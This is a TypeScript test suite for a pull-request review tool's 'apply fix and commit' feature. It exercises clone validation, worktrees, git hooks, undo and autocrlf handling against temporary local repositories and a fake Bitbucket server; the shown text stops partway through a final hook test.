// SPDX-License-Identifier: AGPL-3.0-or-later
// Copyright (c) 2026 Ihor Lifanov

// Plan r3 S-APPLY: clone checks, apply, commit, hooks, undo, and cache commits. Real git in temp folders, no network.
// The fake Bitbucket on 127.0.0.1 serves the PR. Git in the clone reads a temp HOME, so no user config of this machine applies.
import type { Database } from "bun:sqlite";
import { afterAll, afterEach, beforeAll, describe, expect, test } from "bun:test";
import {
  chmodSync,
  existsSync,
  mkdirSync,
  mkdtempSync,
  readFileSync,
  realpathSync,
  rmSync,
  statSync,
  utimesSync,
  writeFileSync,
} from "node:fs";
import { tmpdir } from "node:os";
import { join, resolve } from "node:path";
import { createApp } from "../../src/server/app";
import { writeConfig } from "../../src/server/config";
import { createLive } from "../../src/server/live";
import { createOutbox } from "../../src/server/publish/outbox";
import { buildPatch, commitIndex } from "../../src/server/review/clone";
import { git, gitEnv } from "../../src/server/review/git";
import { createReviewJobs, revisedText } from "../../src/server/review/jobs";
import { cachePath, gitSetup, syncCache } from "../../src/server/review/workspace";
import { createSecrets } from "../../src/server/secrets";
import { createSettings } from "../../src/server/settings";
import { createSyncEngine } from "../../src/server/sync/engine";
import type { CloneDto, CloneProblem, FixCommitDto, FixConflict, FixDto, ReviewItemDto } from "../../src/shared/dto";
import type { ReplyPayload } from "../../src/shared/review";
import { FAKE_TOKEN, FAKE_USER, key, type Reply, startFakeBitbucket } from "../support/fake-bitbucket";
import { ACTIVITIES_PATH, activities, DASHBOARD_PATH, onePage, ownPr, PR_PATH, PR_REF } from "../support/scenarios";

process.env.REVIEW_LOOP_SECRETS = "memory";
const SLOW = 120_000;
const PORT = 7317;
const ORIGIN = `http://127.0.0.1:${PORT}`;
const SESSION = "s".repeat(64);
const HEADERS: Record<string, string> = {
  host: `127.0.0.1:${PORT}`,
  origin: ORIGIN,
  "x-rl-session": SESSION,
  "content-type": "application/json",
};
const ROOT = 1000003;
const BRANCH = "fix/lock";

const FLUSH = [
  "export function flush(cache: Cache) {",
  "  for (const entry of cache.dirty()) {",
  "    const lock = cache.lock();",
  "    write(entry);",
  "    lock.release();",
  "  }",
  "}",
  "",
].join("\n");
const PACKAGE = `${JSON.stringify({ name: "sample", scripts: { test: "bun test" }, "lint-staged": { "*.ts": "biome check" } }, null, 2)}\n`;
// The edits of the fix run. 1 and 2 belong to thread ROOT. 3 changes the README.
const EDITS = [
  {
    path: "src/flush.ts",
    old: "    write(entry);\n    lock.release();\n",
    new: "    try {\n      write(entry);\n    } finally {\n      lock.release();\n    }\n",
  },
  { path: "docs/flush.md", old: "", new: "Flush order.\n" },
  { path: "README.md", old: "# Sample", new: "# Sample repo" },
];

let root: string;
let remote: string;
let setupEnv: Record<string, string>;
let heads: { base: string; main: string; source: string };
const saved: Record<string, string | undefined> = {};

// A bare remote: main, and the PR source branch fix/lock with one commit.
beforeAll(async () => {
  root = realpathSync.native(mkdtempSync(join(tmpdir(), "rl-apply-")));
  // Git in the clone reads $HOME/.gitconfig. A temp HOME keeps the user config of this machine out.
  const home = join(root, "home");
  mkdirSync(home);
  for (const k of ["HOME", "XDG_CONFIG_HOME"]) saved[k] = process.env[k];
  process.env.HOME = home;
  process.env.XDG_CONFIG_HOME = join(home, ".config");
  writeFileSync(join(root, "empty.gitconfig"), "");
  setupEnv = {
    ...gitEnv(join(root, "empty.gitconfig")),
    GIT_AUTHOR_NAME: "Setup",
    GIT_AUTHOR_EMAIL: "setup@example.invalid",
    GIT_COMMITTER_NAME: "Setup",
    GIT_COMMITTER_EMAIL: "setup@example.invalid",
  };
  remote = join(root, "remote.git");
  await git(["init", "-q", "--bare", "--template=", remote], { env: setupEnv });
  const base = await commitFiles(
    null,
    { "src/flush.ts": FLUSH.replace("    write(entry);\n", "    write(entry, 0);\n"), "README.md": "# Sample\n", "package.json": PACKAGE },
    "base",
  );
  const main = await commitFiles(base, { "docs/main.md": "main\n" }, "main moves");
  const source = await commitFiles(base, { "src/flush.ts": FLUSH }, "Lock each entry");
  await rg(["update-ref", "refs/heads/main", main]);
  await rg(["update-ref", `refs/heads/${BRANCH}`, source]);
  await rg(["update-ref", "refs/pull-requests/2/from", source]);
  heads = { base, main, source };
});

afterAll(() => {
  for (const [k, v] of Object.entries(saved)) {
    if (v === undefined) delete process.env[k];
    else process.env[k] = v;
  }
  rmSync(root, { recursive: true, force: true, maxRetries: 3 });
});

const cleanup: (() => unknown)[] = [];
afterEach(async () => {
  for (const f of cleanup.splice(0).reverse()) await f();
});

const rg = async (args: string[], stdin?: string) => (await git(["--git-dir", remote, ...args], { env: setupEnv, stdin })).trim();
let blobs = 0;
async function commitFiles(parent: string | null, files: Record<string, string>, msg: string) {
  const index = join(root, `setup-${blobs++}.index`);
  const env = { ...setupEnv, GIT_INDEX_FILE: index };
  const g = async (args: string[], stdin?: string) => (await git(["--git-dir", remote, ...args], { env, stdin })).trim();
  await g(parent ? ["read-tree", parent] : ["read-tree", "--empty"]);
  for (const [path, text] of Object.entries(files)) {
    const sha = await g(["hash-object", "-w", "--no-filters", "--stdin"], text);
    await g(["update-index", "--add", "--cacheinfo", `100644,${sha},${path}`]);
  }
  return g(["commit-tree", await g(["write-tree"]), ...(parent ? ["-p", parent] : []), "-m", msg]);
}

// Read-only checks and test setup in a clone. The isolated env ignores the temp HOME too.
const cg = async (path: string, args: string[], stdin?: string) => (await git(["-C", path, ...args], { env: setupEnv, stdin })).trim();

let clones = 0;
// A clone of the remote on fix/lock. The clone config holds the identity. autocrlf: the line ending setting at checkout.
async function makeClone(o: { autocrlf?: boolean; args?: string[]; branch?: string } = {}) {
  const path = join(root, "clones", `c${clones++}`);
  mkdirSync(join(root, "clones"), { recursive: true });
  const crlf = o.autocrlf ? "true" : "false";
  await git(["-c", `core.autocrlf=${crlf}`, "clone", "-q", ...(o.args ?? ["--branch", BRANCH]), remote, path], { env: setupEnv });
  const config: [string, string][] = [
    ["user.name", "Clone User"],
    ["user.email", "clone@example.test"],
    ["core.autocrlf", crlf],
    ["commit.gpgsign", "false"],
  ];
  for (const [k, v] of config) await cg(path, ["config", k, v]);
  if (o.branch) await cg(path, ["checkout", "-q", "-b", o.branch]);
  return realpathSync.native(path);
}

const HOOK = (body: string) => `#!/bin/sh\n${body}\n`;
function hook(clone: string, name: string, body: string) {
  const p = join(clone, ".git", "hooks", name);
  mkdirSync(join(clone, ".git", "hooks"), { recursive: true });
  writeFileSync(p, HOOK(body));
  chmodSync(p, 0o755);
}

async function setup() {
  const pr = ownPr() as ReturnType<typeof ownPr> & {
    fromRef: { id: string; displayId: string; latestCommit: string };
    toRef: { latestCommit: string };
  };
  Object.assign(pr.fromRef, { id: `refs/heads/${BRANCH}`, displayId: BRANCH, latestCommit: heads.source });
  pr.toRef.latestCommit = heads.main;
  const ok = (body: unknown): Reply => ({ status: 200, body });
  const fake = startFakeBitbucket({
    routes: {
      [key("GET", DASHBOARD_PATH)]: (req) => ok(onePage(new URL(req.url).searchParams.get("role") === "AUTHOR" ? [pr] : [])),
      [key("GET", PR_PATH)]: () => ok(pr),
      [key("GET", ACTIVITIES_PATH)]: () => ok(onePage(activities("activities-nested-reply.json"))),
    },
  });
  const dir = realpathSync.native(mkdtempSync(join(root, "data-")));
  writeConfig(dir, { baseUrl: fake.url, userSlug: FAKE_USER, notifications: false });
  const secrets = createSecrets(null);
  await secrets.set(FAKE_TOKEN);
  const settings = createSettings({ dir, secrets });
  const live = createLive();
  const sync = createSyncEngine({ settings, live });
  const review = createReviewJobs({ settings, live, dataDir: dir, runnerCommand: [process.execPath, "--version"] });
  const outbox = createOutbox({ settings, live });
  // No test opens the OS file manager. opens: the answer of the next calls.
  const folders = { opens: true, paths: [] as string[] };
  const openFolder = async (path: string) => {
    folders.paths.push(path);
    return folders.opens;
  };
  const app = createApp({ port: PORT, token: SESSION, live, settings, sync, review, outbox, openFolder });
  cleanup.push(async () => {
    await outbox.stop();
    sync.stop();
    settings.close();
    fake.stop();
  });
  await sync.syncNow();
  const db = settings.db() as Database;
  const { id } = db.query("SELECT id FROM pull_request WHERE pr_id = $id").get({ id: PR_REF.id }) as { id: number };
  const gitRemote = { url: remote, sourceUrl: remote, sourceRef: `refs/heads/${BRANCH}`, targetRef: "refs/heads/main", fetchConfig: [] };
  await syncCache({ dataDir: dir, pr: { ref: PR_REF, sourceHead: heads.source, targetHead: heads.main }, remote: gitRemote });
  const cache = cachePath(dir, PR_REF);

  const { id: run } = db
    .query(
      `INSERT INTO review_run (pr, kind, profile, note, idem_key, source_head, target_head, status, started_at, finished_at)
      VALUES ($pr, 'fix', 'general', '', 'fix', $s, $t, 'completed', 1, 2) RETURNING id`,
    )
    .get({ pr: id, s: heads.source, t: heads.main }) as { id: number };
  // item: the review_item ID of a finding edit. A finding edit has no thread.
  const edit = (e: { path: string; old: string; new: string }, thread: number | null = ROOT, item: number | null = null) =>
    (
      db
        .query(
          `INSERT INTO fix_edit (run, ord, thread, item, path, old, new, start, rows_json)
          VALUES ($run, 0, $thread, $item, $path, $old, $new, 0, '[]') RETURNING id`,
        )
        .get({ run, thread, item, path: e.path, old: e.old, new: e.new }) as { id: number }
    ).id;
  const ids = EDITS.map((e) => edit(e));
  // An open reply draft of thread ROOT. The commit supersedes it.
  const { id: draft } = db
    .query(
      `INSERT INTO review_item (run, kind, payload_json, body, thread) VALUES ($run, 'reply', $payload, 'Will do.', $thread) RETURNING id`,
    )
    .get({
      run,
      thread: ROOT,
      payload: JSON.stringify({ thread: ROOT, action: "reply", body: "Will do.", reason: "R.", evidenceStatus: "code", replyTo: ROOT }),
    }) as {
    id: number;
  };

  const call = async <T>(method: string, path: string, body?: unknown, headers = HEADERS) => {
    const res = await app.request(`${ORIGIN}${path}`, {
      method,
      headers,
      body: body === undefined ? undefined : JSON.stringify(body),
    });
    const text = await res.text();
    let json: unknown = text;
    try {
      json = JSON.parse(text);
    } catch {}
    return { status: res.status, body: json as T };
  };
  // echo: the folder of the newest PUT or GET of the clone. Apply sends it back, as the Apply dialog does.
  let echo: string | undefined;
  const setClone = async (path: string) => {
    const r = await call<CloneDto & { error?: string }>("PUT", `/api/prs/${id}/clone`, { path });
    if (r.status === 200) echo = r.body.path ?? undefined;
    return r;
  };
  const getClone = async () => {
    const r = await call<CloneDto>("GET", `/api/prs/${id}/clone`);
    echo = r.body.path ?? undefined;
    return r;
  };
  const apply = (
    edits: number[],
    mode: "clone" | "cache" = "clone",
    message = "Fix review comment 1000003 on PR 2",
    o: { path?: string } = { path: echo },
  ) => call<FixCommitDto & FixConflict>("POST", `/api/fix-runs/${run}/commit`, { edits, message, mode, ...o });
  const undo = (fix: number) => call<FixCommitDto & FixConflict>("POST", `/api/fix-commits/${fix}/undo`);
  const row = (fix: number) =>
    db.query("SELECT * FROM fix_commit WHERE id = $id").get({ id: fix }) as { state: string; commit_hash: string | null };
  const items = () =>
    db.query("SELECT id, status, revision, body, payload_json FROM review_item WHERE kind = 'reply' ORDER BY id").all() as {
      id: number;
      status: string;
      revision: number;
      body: string;
      payload_json: string;
    }[];
  const newest = () =>
    (
      db
        .query(
          "SELECT comment_id FROM comment WHERE pr = $pr AND root_id = $root AND tombstoned_at IS NULL ORDER BY created_at DESC, comment_id DESC LIMIT 1",
        )
        .get({ pr: id, root: ROOT }) as { comment_id: number }
    ).comment_id;
  return { pr, fake, db, id, run, ids, edit, draft, dir, cache, call, setClone, getClone, apply, undo, row, items, newest, folders, live };
}

// HEAD and the status, to prove that a refused apply changed nothing.
const snapshot = async (clone: string) => [await cg(clone, ["rev-parse", "HEAD"]), await cg(clone, ["status", "--porcelain"])];

describe("clone path", () => {
  test(
    "PUT refuses a relative path, a subfolder, a folder in the data folder, and a bare repository; DELETE clears the path",
    async () => {
      const s = await setup();
      const clone = await makeClone();
      const inData = join(s.dir, "clone");
      await git(["init", "-q", inData], { env: setupEnv });
      for (const [path, text] of [
        ["relative/clone", "absolute"],
        [join(clone, "src"), "top folder"],
        [inData, "data folder"],
        [remote, "bare"],
        [join(root, "nothing"), "does not exist"],
      ] as const) {
        const r = await s.setClone(path);
        expect(r.status).toBe(400);
        expect(r.body.error).toContain(text);
      }
      const r = await s.setClone(clone);
      expect(r.status).toBe(200);
      expect(r.body).toEqual({ path: clone, clone, problems: [], branch: BRANCH, head: heads.source });
      expect((await s.call<CloneDto>("GET", `/api/prs/${s.id}/clone`)).body.path).toBe(clone);
      expect((await s.call("DELETE", `/api/prs/${s.id}/clone`)).status).toBe(204);
      const gone = await s.call<CloneDto>("GET", `/api/prs/${s.id}/clone`);
      expect(gone.body.problems.map((p) => p.kind)).toEqual(["not_set"]);
      const apply = await s.apply([s.ids[0] as number]);
      expect([apply.status, apply.body.problems?.map((p) => p.kind)]).toEqual([409, ["not_set"]]);
    },
    SLOW,
  );

  test(
    "open-folder opens the stored clone path only, never a path from the request; no file manager gives 501 with the path",
    async () => {
      const s = await setup();
      const open = (id: number, body?: unknown) =>
        s.call<{ error?: string; path?: string }>("POST", `/api/prs/${id}/clone/open-folder`, body);
      expect(await open(s.id)).toEqual({ status: 404, body: { error: "Set the folder of your clone of this repository." } });
      expect((await open(999_999)).status).toBe(404);
      expect(s.folders.paths).toEqual([]);

      const clone = await makeClone();
      expect((await s.setClone(clone)).status).toBe(200);
      expect((await s.call("GET", "/api/clones")).body).toEqual([
        { project: PR_REF.project, repo: PR_REF.repo, path: clone, pr: s.id, missing: false },
      ]);
      // A path in the body changes nothing.
      expect((await open(s.id, { path: root })).status).toBe(204);
      expect(s.folders.paths).toEqual([clone]);
      s.folders.opens = false;
      expect(await open(s.id)).toEqual({
        status: 501,
        body: { error: "No file manager opened the folder. Copy the path.", path: clone },
      });
      expect(s.folders.paths).toEqual([clone, clone]);

      // A clone folder that moved: no opener call, and the list marks it.
      rmSync(clone, { recursive: true, force: true, maxRetries: 3 });
      expect(await open(s.id)).toEqual({ status: 409, body: { error: "The clone folder does not exist." } });
      expect(s.folders.paths).toEqual([clone, clone]);
      // The worktree list fails in a missing folder. The PR folder is then the clone.
      expect((await s.call<{ error?: string }>("POST", `/api/prs/${s.id}/clone/open-folder?worktree=1`)).status).toBe(409);
      expect(s.folders.paths).toEqual([clone, clone]);
      const gone = await s.getClone();
      expect([gone.body.path, gone.body.clone, gone.body.problems.map((p) => p.kind)]).toEqual([clone, clone, ["missing"]]);
      const apply = await s.apply([s.ids[0] as number]);
      expect([apply.status, apply.body.problems?.map((p) => p.kind)]).toEqual([409, ["missing"]]);
      expect((await s.call<{ missing: boolean }[]>("GET", "/api/clones")).body.map((c) => c.missing)).toEqual([true]);
      expect((await s.call("DELETE", `/api/prs/${s.id}/clone`)).status).toBe(204);
      expect((await s.call("GET", "/api/clones")).body).toEqual([]);
    },
    SLOW,
  );
});

describe("clone checks", () => {
  const cases: [string, (clone: string, s: Awaited<ReturnType<typeof setup>>) => Promise<unknown>, CloneProblem][] = [
    ["detached HEAD", (c) => cg(c, ["checkout", "-q", "--detach"]), "detached"],
    ["another branch", (c) => cg(c, ["checkout", "-q", "-b", "other"]), "branch"],
    ["a tracked edit", async (c) => writeFileSync(join(c, "package.json"), "{}\n"), "dirty"],
    [
      "a staged edit",
      async (c) => {
        writeFileSync(join(c, "new.txt"), "x\n");
        await cg(c, ["add", "new.txt"]);
      },
      "dirty",
    ],
    ["a merge in progress", async (c) => writeFileSync(join(c, ".git", "MERGE_HEAD"), `${heads.main}\n`), "busy"],
    ["no identity", (c) => cg(c, ["config", "--unset", "user.email"]), "identity"],
    [
      "a live head that the clone lacks",
      async (_c, s) => {
        s.pr.fromRef.latestCommit = await commitFiles(heads.source, { "docs/later.md": "later\n" }, "Later");
      },
      "behind",
    ],
    [
      "a live head that is not in the branch",
      async (_c, s) => {
        s.pr.fromRef.latestCommit = heads.main;
      },
      "diverged",
    ],
  ];
  for (const [name, change, kind] of cases)
    test(
      `${name} gives 409 ${kind}, and the clone stays unchanged`,
      async () => {
        const s = await setup();
        const clone = await makeClone();
        expect((await s.setClone(clone)).status).toBe(200);
        await change(clone, s);
        const before = await snapshot(clone);
        const r = await s.apply([s.ids[0] as number]);
        expect(r.status).toBe(409);
        expect(r.body.problems.map((p) => p.kind)).toContain(kind);
        expect(await snapshot(clone)).toEqual(before);
        expect(s.db.query("SELECT COUNT(*) AS n FROM fix_commit").get()).toEqual({ n: 0 });
      },
      SLOW,
    );

  test(
    "a clone without the head of the fix run gives no_base",
    async () => {
      const s = await setup();
      const clone = await makeClone({ args: ["--no-local", "--single-branch", "--branch", "main"], branch: BRANCH });
      expect((await s.setClone(clone)).status).toBe(200);
      const r = await s.apply([s.ids[0] as number]);
      expect(r.status).toBe(409);
      expect(r.body.problems.map((p) => p.kind)).toEqual(["no_base", "behind"]);
    },
    SLOW,
  );

  test(
    "untracked files and a local commit ahead are allowed",
    async () => {
      const s = await setup();
      const clone = await makeClone();
      writeFileSync(join(clone, "notes.txt"), "untracked\n");
      writeFileSync(join(clone, "docs-local.md"), "local\n");
      await cg(clone, ["add", "docs-local.md"]);
      await cg(clone, ["commit", "-q", "-m", "Local commit"]);
      const ahead = await cg(clone, ["rev-parse", "HEAD"]);
      expect((await s.setClone(clone)).status).toBe(200);
      const r = await s.apply([s.ids[0] as number]);
      expect(r.status).toBe(201);
      expect(r.body.before).toBe(ahead);
      expect(await cg(clone, ["rev-parse", "HEAD^"])).toBe(ahead);
      expect(await cg(clone, ["status", "--porcelain"])).toBe("?? notes.txt");
    },
    SLOW,
  );
});

// docs/plans/pr-worktree.md: Apply uses the worktree of the clone that has the source branch checked out.
// In a linked worktree .git is a file, so these tests write no hook and no state file there.
describe("worktrees", () => {
  let trees = 0;
  const addWorktree = async (clone: string, opts: string[], ref: string, dir = join(root, "clones", `w${trees++}`)) => {
    await cg(clone, ["worktree", "add", "-q", ...opts, dir, ref]);
    return realpathSync.native(dir);
  };
  const rows = (s: Awaited<ReturnType<typeof setup>>) => s.db.query("SELECT clone_path FROM fix_commit").all();
  const CHANGED = "The folder of this pull request changed. Check the clone again.";

  test(
    "a worktree with the source branch: GET names it, Apply commits there, the clone stays unchanged, and Undo works",
    async () => {
      const s = await setup();
      const clone = await makeClone({ branch: "other" });
      const wt = await addWorktree(clone, [], BRANCH);
      const set = await s.setClone(clone);
      expect(set.body).toEqual({ path: wt, clone, problems: [], branch: BRANCH, head: heads.source });
      expect((await s.getClone()).body).toEqual(set.body);
      const before = await snapshot(clone);
      const r = await s.apply([s.ids[0] as number]);
      expect(r.status).toBe(201);
      expect(r.body).toMatchObject({ mode: "clone", state: "committed", branch: BRANCH, before: heads.source });
      expect(rows(s)).toEqual([{ clone_path: wt }]);
      expect(await cg(wt, ["rev-parse", "HEAD^"])).toBe(heads.source);
      expect(readFileSync(join(wt, "src/flush.ts"), "utf8")).toContain("} finally {");
      expect(await snapshot(clone)).toEqual(before);

      expect((await s.undo(r.body.id)).status).toBe(200);
      expect(await snapshot(wt)).toEqual([heads.source, ""]);
      expect(await snapshot(clone)).toEqual(before);
    },
    SLOW,
  );

  test(
    "two worktrees with the source branch give several; Apply gives 409 several and changes nothing",
    async () => {
      const s = await setup();
      const clone = await makeClone({ branch: "other" });
      const a = await addWorktree(clone, [], BRANCH);
      const b = await addWorktree(clone, ["-f"], BRANCH);
      const set = await s.setClone(clone);
      expect([set.body.path, set.body.clone, set.body.problems.map((p) => p.kind)]).toEqual([clone, clone, ["several", "branch"]]);
      expect(set.body.problems[0]?.text).toBe(
        "Two or more worktrees of the clone have the source branch checked out. Keep it in one worktree.",
      );
      const before = [await snapshot(clone), await snapshot(a), await snapshot(b)];
      const r = await s.apply([s.ids[0] as number]);
      expect([r.status, r.body.problems?.map((p) => p.kind)]).toEqual([409, ["several"]]);
      expect([await snapshot(clone), await snapshot(a), await snapshot(b)]).toEqual(before);
      expect(rows(s)).toEqual([]);
    },
    SLOW,
  );

  const ignored: [string, (clone: string, s: Awaited<ReturnType<typeof setup>>) => Promise<unknown>][] = [
    ["a detached worktree", (c) => addWorktree(c, ["--detach"], BRANCH)],
    ["a worktree in the data folder", (c, s) => addWorktree(c, [], BRANCH, join(s.dir, "wt"))],
    [
      "a prunable worktree",
      async (c) => {
        rmSync(await addWorktree(c, [], BRANCH), { recursive: true, force: true, maxRetries: 3 });
        expect(await cg(c, ["worktree", "list", "--porcelain"])).toContain("\nprunable ");
      },
    ],
  ];
  for (const [name, add] of ignored)
    test(
      `${name} does not count: GET gives the clone and the problem branch`,
      async () => {
        const s = await setup();
        const clone = await makeClone({ branch: "other" });
        await add(clone, s);
        const r = await s.setClone(clone);
        expect([r.status, r.body.path, r.body.clone, r.body.problems.map((p) => p.kind)]).toEqual([200, clone, clone, ["branch"]]);
      },
      SLOW,
    );

  test(
    "Apply refuses an absent or another echoed folder with 409 and changes nothing",
    async () => {
      const s = await setup();
      const clone = await makeClone();
      const other = await makeClone();
      expect((await s.setClone(clone)).body.path).toBe(clone);
      const before = await snapshot(clone);
      for (const o of [{}, { path: other }]) {
        const r = await s.apply([s.ids[0] as number], "clone", undefined, o);
        expect(r).toEqual({ status: 409, body: { error: CHANGED, problems: [] } as never });
      }
      expect(await snapshot(clone)).toEqual(before);
      expect(rows(s)).toEqual([]);
      expect((await s.apply([s.ids[0] as number])).status).toBe(201);
    },
    SLOW,
  );

  test(
    "open-folder?worktree=1 opens the worktree with the source branch; without the flag it opens the clone",
    async () => {
      const s = await setup();
      const clone = await makeClone({ branch: "other" });
      const wt = await addWorktree(clone, [], BRANCH);
      expect((await s.setClone(clone)).status).toBe(200);
      const open = (q: string) => s.call("POST", `/api/prs/${s.id}/clone/open-folder${q}`);
      expect((await open("?worktree=1")).status).toBe(204);
      expect((await open("")).status).toBe(204);
      expect(s.folders.paths).toEqual([wt, clone]);
      expect((await open("?worktree=2")).status).toBe(400);
      expect(s.folders.paths).toHaveLength(2);
    },
    SLOW,
  );
});

describe("apply and commit", () => {
  test(
    "one commit on the branch with parent before, only the patch paths, the clone identity, and a Fixed in draft",
    async () => {
      const s = await setup();
      const clone = await makeClone();
      expect((await s.setClone(clone)).status).toBe(200);
      const r = await s.apply(s.ids);
      expect(r.status).toBe(201);
      const head = await cg(clone, ["rev-parse", "HEAD"]);
      expect(r.body).toMatchObject({ mode: "clone", state: "committed", branch: BRANCH, before: heads.source, commit: head, fetch: null });
      expect(r.body.edits).toEqual(s.ids);
      expect(r.body.short).toBe(await cg(clone, ["rev-parse", "--short", "HEAD"]));
      expect(await cg(clone, ["rev-parse", "HEAD^"])).toBe(heads.source);
      expect(await cg(clone, ["rev-list", "--count", `${heads.source}..HEAD`])).toBe("1");
      expect((await cg(clone, ["diff-tree", "--no-commit-id", "--name-only", "-r", "HEAD"])).split("\n")).toEqual([
        "README.md",
        "docs/flush.md",
        "src/flush.ts",
      ]);
      expect(await cg(clone, ["log", "-1", "--format=%an <%ae>|%cn|%s"])).toBe(
        "Clone User <clone@example.test>|Clone User|Fix review comment 1000003 on PR 2",
      );
      expect(await cg(clone, ["status", "--porcelain"])).toBe("");
      expect(readFileSync(join(clone, "src/flush.ts"), "utf8")).toContain("    } finally {\n");

      const [draft, fixed] = s.items();
      expect(draft).toMatchObject({ id: s.draft, status: "discarded", revision: 1 });
      // thread-outcome.md: the draft keeps the untouched answer. The run has no note reply, so the line names only the commit.
      expect(fixed).toMatchObject({ status: "new", body: `Will do.\n\nFixed in ${r.body.short}.` });
      const payload = JSON.parse(fixed?.payload_json ?? "{}") as ReplyPayload;
      expect(payload).toMatchObject({
        thread: ROOT,
        action: "reply",
        replyTo: s.newest(),
        fix: { id: r.body.id, commit: head, replaced: [s.draft] },
        threadOpen: true,
      });
    },
    SLOW,
  );

  test(
    "a subset gives only its hunks; the same POST again returns the same row",
    async () => {
      const s = await setup();
      const clone = await makeClone();
      expect((await s.setClone(clone)).status).toBe(200);
      const one = [s.ids[2] as number];
      const r = await s.apply(one);
      expect(r.status).toBe(201);
      expect(await cg(clone, ["diff-tree", "--no-commit-id", "--name-only", "-r", "HEAD"])).toBe("README.md");
      const again = await s.apply(one);
      expect(again.status).toBe(200);
      expect(again.body).toEqual(r.body);
      expect(await cg(clone, ["rev-list", "--count", `${heads.source}..HEAD`])).toBe("1");
    },
    SLOW,
  );

  test(
    "a conflict with a local commit gives 409 patch; HEAD and the status stay",
    async () => {
      const s = await setup();
      const clone = await makeClone();
      writeFileSync(join(clone, "src/flush.ts"), FLUSH.replace("    lock.release();\n", "    lock.free();\n"));
      await cg(clone, ["commit", "-q", "-am", "Local change"]);
      expect((await s.setClone(clone)).status).toBe(200);
      const before = await snapshot(clone);
      const r = await s.apply([s.ids[0] as number]);
      expect(r.status).toBe(409);
      expect(r.body.problems.map((p) => p.kind)).toEqual(["patch"]);
      expect(await snapshot(clone)).toEqual(before);
      expect(s.db.query("SELECT COUNT(*) AS n FROM fix_commit").get()).toEqual({ n: 0 });
    },
    SLOW,
  );

  test(
    "core.autocrlf=true on an LF repository: the apply works and the committed blobs equal the blobs of T",
    async () => {
      const s = await setup();
      const clone = await makeClone({ autocrlf: true });
      expect(readFileSync(join(clone, "src/flush.ts"), "utf8")).toContain("\r\n");
      expect((await s.setClone(clone)).status).toBe(200);
      const r = await s.apply(s.ids);
      expect(r.status).toBe(201);
      const edits = EDITS.map((e, i) => ({ ...e, id: s.ids[i] as number }));
      const patch = await buildPatch(s.cache, gitSetup(s.dir).env, heads.source, edits);
      if ("error" in patch) throw new Error(patch.error);
      for (const path of ["src/flush.ts", "docs/flush.md", "README.md"])
        expect(await cg(clone, ["rev-parse", `HEAD:${path}`])).toBe(
          (await git([`--git-dir=${s.cache}`, "rev-parse", `${patch.tree}:${path}`], { env: setupEnv })).trim(),
        );
      // docs/plans/judge-feedback.md section 4.3: the line ending conversion of the clone does not stop the exact copy.
      const { copy } = s.db.query("SELECT copy_hash AS copy FROM fix_commit WHERE id = $id").get({ id: r.body.id }) as { copy: string };
      expect((await git([`--git-dir=${s.cache}`, "rev-parse", `${copy}^{tree}`], { env: setupEnv })).trim()).toBe(patch.tree);
      expect(await cg(clone, ["status", "--porcelain"])).toBe("");
    },
    SLOW,
  );

  test(
    "a patch file with a new time and the same content applies, and Undo resets over it",
    async () => {
      const s = await setup();
      const clone = await makeClone();
      expect((await s.setClone(clone)).status).toBe(200);
      const file = join(clone, "src/flush.ts");
      const old = new Date("2020-01-01T00:00:00Z");
      utimesSync(file, old, old);
      const r = await s.apply([s.ids[0] as number]);
      expect(r.status).toBe(201);
      expect(await cg(clone, ["rev-parse", "HEAD^"])).toBe(heads.source);
      // `reset --keep` refuses a file that is "not uptodate" in the index file.
      utimesSync(file, old, old);
      const u = await s.undo(r.body.id);
      expect([u.status, u.body.state]).toEqual([200, "undone"]);
      expect(await cg(clone, ["rev-parse", "HEAD"])).toBe(heads.source);
      expect(await cg(clone, ["status", "--porcelain"])).toBe("");
    },
    SLOW,
  );

  test(
    "GIT_DIR and GIT_WORK_TREE in the app env change nothing",
    async () => {
      const s = await setup();
      const clone = await makeClone();
      const other = await makeClone();
      expect((await s.setClone(clone)).status).toBe(200);
      const keep = { dir: process.env.GIT_DIR, tree: process.env.GIT_WORK_TREE };
      process.env.GIT_DIR = join(other, ".git");
      process.env.GIT_WORK_TREE = other;
      try {
        expect((await s.apply([s.ids[2] as number])).status).toBe(201);
      } finally {
        if (keep.dir === undefined) delete process.env.GIT_DIR;
        else process.env.GIT_DIR = keep.dir;
        if (keep.tree === undefined) delete process.env.GIT_WORK_TREE;
        else process.env.GIT_WORK_TREE = keep.tree;
      }
      expect(await cg(clone, ["rev-parse", "HEAD^"])).toBe(heads.source);
      expect(await cg(other, ["rev-parse", "HEAD"])).toBe(heads.source);
      expect(await cg(other, ["status", "--porcelain"])).toBe("");
    },
    SLOW,
  );
});

describe("hooks", () => {
  test(
    "pre-commit, prepare-commit-msg, commit-msg, and post-commit run once each",
    async () => {
      const s = await setup();
      const clone = await makeClone();
      const canary = join(root, `canary-${clones}.txt`).replaceAll("\\", "/");
      for (const name of ["pre-commit", "prepare-commit-msg", "commit-msg", "post-commit"])
        hook(clone, name, `echo ${name} >> "${canary}"`);
      expect((await s.setClone(clone)).status).toBe(200);
      expect((await s.apply([s.ids[0] as number])).status).toBe(201);
      expect(readFileSync(canary, "utf8").split("\n").filter(Boolean).sort()).toEqual([
        "commit-msg",
        "post-commit",
        "pre-commit",
        "prepare-commit-msg",
      ]);
    },
    SLOW,
  );

  test(
    "a failing commit-msg hook leaves the edits staged with its stderr; Undo restores the index and the files",
    async () => {
      const s = await setup();
      const clone = await makeClone();
      hook(clone, "commit-msg", 'echo "COMMIT-MSG-REFUSES" >&2\nexit 1');
      expect((await s.setClone(clone)).status).toBe(200);
      const r = await s.apply(s.ids);
      expect(r.status).toBe(409);
      expect(r.body.error).toContain("COMMIT-MSG-REFUSES");
      expect(r.body.error).toContain("stay staged");
      const fix = s.db.query("SELECT id, state FROM fix_commit").get() as { id: number; state: string };
      expect(fix.state).toBe("staged");
      expect(await cg(clone, ["rev-parse", "HEAD"])).toBe(heads.source);
      expect((await cg(clone, ["diff", "--cached", "--name-only"])).split("\n")).toEqual(["README.md", "docs/flush.md", "src/flush.ts"]);
      // The same POST returns the staged row. It does not apply again.
      expect((await s.apply(s.ids)).body).toMatchObject({ id: fix.id, state: "staged" });

      const u = await s.undo(fix.id);
      expect(u.status).toBe(200);
      expect(u.body.state).toBe("undone");
      expect(await cg(clone, ["status", "--porcelain"])).toBe("");
      expect(existsSync(join(clone, "docs/flush.md"))).toBe(false);
      expect(readFileSync(join(clone, "src/flush.ts"), "utf8")).toBe(FLUSH);
    },
    SLOW,
  );

  test(
    "core.autocrlf=true: a status by a git without autocrlf smudges the staged entries; Undo still restores the index and the files",
    async () => {
      const s = await setup();
      const clone = await makeClone({ autocrlf: true });
